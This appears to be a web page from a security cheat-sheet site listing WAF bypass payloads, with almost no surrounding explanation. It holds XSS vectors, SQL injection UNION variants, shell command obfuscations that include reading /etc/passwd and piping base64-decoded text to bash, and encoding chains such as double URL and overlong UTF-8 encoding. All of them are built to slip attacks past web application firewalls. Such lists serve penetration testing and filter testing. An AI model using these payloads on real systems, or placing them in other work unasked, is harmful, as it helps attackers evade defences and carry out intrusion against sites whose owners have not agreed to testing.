---
title: "WAF Bypass Cheat Sheet: Encoding and Payload Variations"
description: >-
  WAF filter testing payloads for XSS, SQL injection and command execution, using encoding chains and request normalization differences.
icon: shield-halved
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# WAF Bypass

## WAF Bypass — Cheat Sheet

{% hint style="info" %}
**What is WAF Bypass?**

WAF bypass exploits differences between the firewall's interpretation of a request and the backend's interpretation. A variant is useful only when it reaches the same application sink and preserves the intended syntax; a changed status code alone is not proof.
{% endhint %}

<details open>

<summary>XSS WAF Bypass</summary>

{% code title="No space tag" overflow="wrap" %}
```html
<svg/onload=alert(1)>
```
{% endcode %}

{% code title="Mixed case event handler" overflow="wrap" %}
```html
<img src=x oNeRrOr=alert(1)>
```
{% endcode %}

{% code title="Template literal bypass" overflow="wrap" %}
```html
<script>alert`1`</script>
```
{% endcode %}

{% code title="Unicode escape in JS" overflow="wrap" %}
```html
<script>\u0061lert(1)</script>
```
{% endcode %}

{% code title="Base64 eval bypass" overflow="wrap" %}
```html
<script>eval(atob("YWxlcnQoMSk="))</script>
```
{% endcode %}

{% code title="fromCharCode bypass" overflow="wrap" %}
```html
<img src=x onerror="eval(String.fromCharCode(97,108,101,114,116,40,49,41))">
```
{% endcode %}

{% code title="SVG animate event" overflow="wrap" %}
```html
<svg><animate onbegin=alert(1) attributeName=x></svg>
```
{% endcode %}

{% code title="Tag nesting polyglot" overflow="wrap" %}
```html
<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>">
```
{% endcode %}

</details>

<details open>

<summary>SQLi WAF Bypass</summary>

{% code title="MySQL inline comment" overflow="wrap" %}
```text
' /*!UNION*/ /*!SELECT*/ 1,2,3--
```
{% endcode %}

{% code title="Comment as whitespace" overflow="wrap" %}
```text
'/**/UNION/**/SELECT/**/1,2,3--
```
{% endcode %}

{% code title="Alternating case" overflow="wrap" %}
```text
' uNiOn SeLeCt 1,2,3--
```
{% endcode %}

{% code title="URL-encoded chars in keywords" overflow="wrap" %}
```text
' UN%49ON SEL%45CT 1,2,3--
```
{% endcode %}

{% code title="Newline between keywords" overflow="wrap" %}
```text
' UNION%0ASELECT%0A1,2,3--
```
{% endcode %}

{% code title="MySQL version comment" overflow="wrap" %}
```text
' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--
```
{% endcode %}

{% code title="Parenthesized keywords" overflow="wrap" %}
```text
' UniOn(SeLeCt(1),(2),(3))--
```
{% endcode %}

{% code title="UNION ALL variant" overflow="wrap" %}
```text
' UNION ALL SELECT 1,2,3--
```
{% endcode %}

</details>

<details open>

<summary>RCE WAF Bypass</summary>

{% code title="Quote insertion in command" overflow="wrap" %}
```text
w'h'o'a'm'i
```
{% endcode %}

{% code title="Backslash insertion" overflow="wrap" %}
```text
w\h\o\a\m\i
```
{% endcode %}

{% code title="Wildcard command bypass" overflow="wrap" %}
```text
/???/??t /???/??????
```
{% endcode %}

{% code title="$IFS space bypass" overflow="wrap" %}
```text
cat${IFS}/etc/passwd
```
{% endcode %}

{% code title="Brace expansion" overflow="wrap" %}
```text
{echo,$(whoami)}
```
{% endcode %}

{% code title="Printf hex-encoded command" overflow="wrap" %}
```text
$(printf '\x69\x64')
```
{% endcode %}

{% code title="Base64 decode and execute" overflow="wrap" %}
```bash
base64 -d <<< "aWQ=" | bash
```
{% endcode %}

{% code title="ANSI-C quoting bypass" overflow="wrap" %}
```text
$0<<<$'\x69\x64'
```
{% endcode %}

</details>

<details open>

<summary>Encoding Chains</summary>

{% code title="Double encode angle brackets" overflow="wrap" %}
```text
Double URL encode: %253Cscript%253E
```
{% endcode %}

{% code title="Fullwidth characters" overflow="wrap" %}
```text
Unicode normalization: ＜script＞alert(1)＜/script＞
```
{% endcode %}

{% code title="Decimal entity in event handler" overflow="wrap" %}
```text
HTML entities in JS context: &#97;lert(1)
```
{% endcode %}

{% code title="Overlong UTF-8 encoding" overflow="wrap" %}
```text
Overlong UTF-8: %C0%BCscript%C0%BE
```
{% endcode %}

</details>
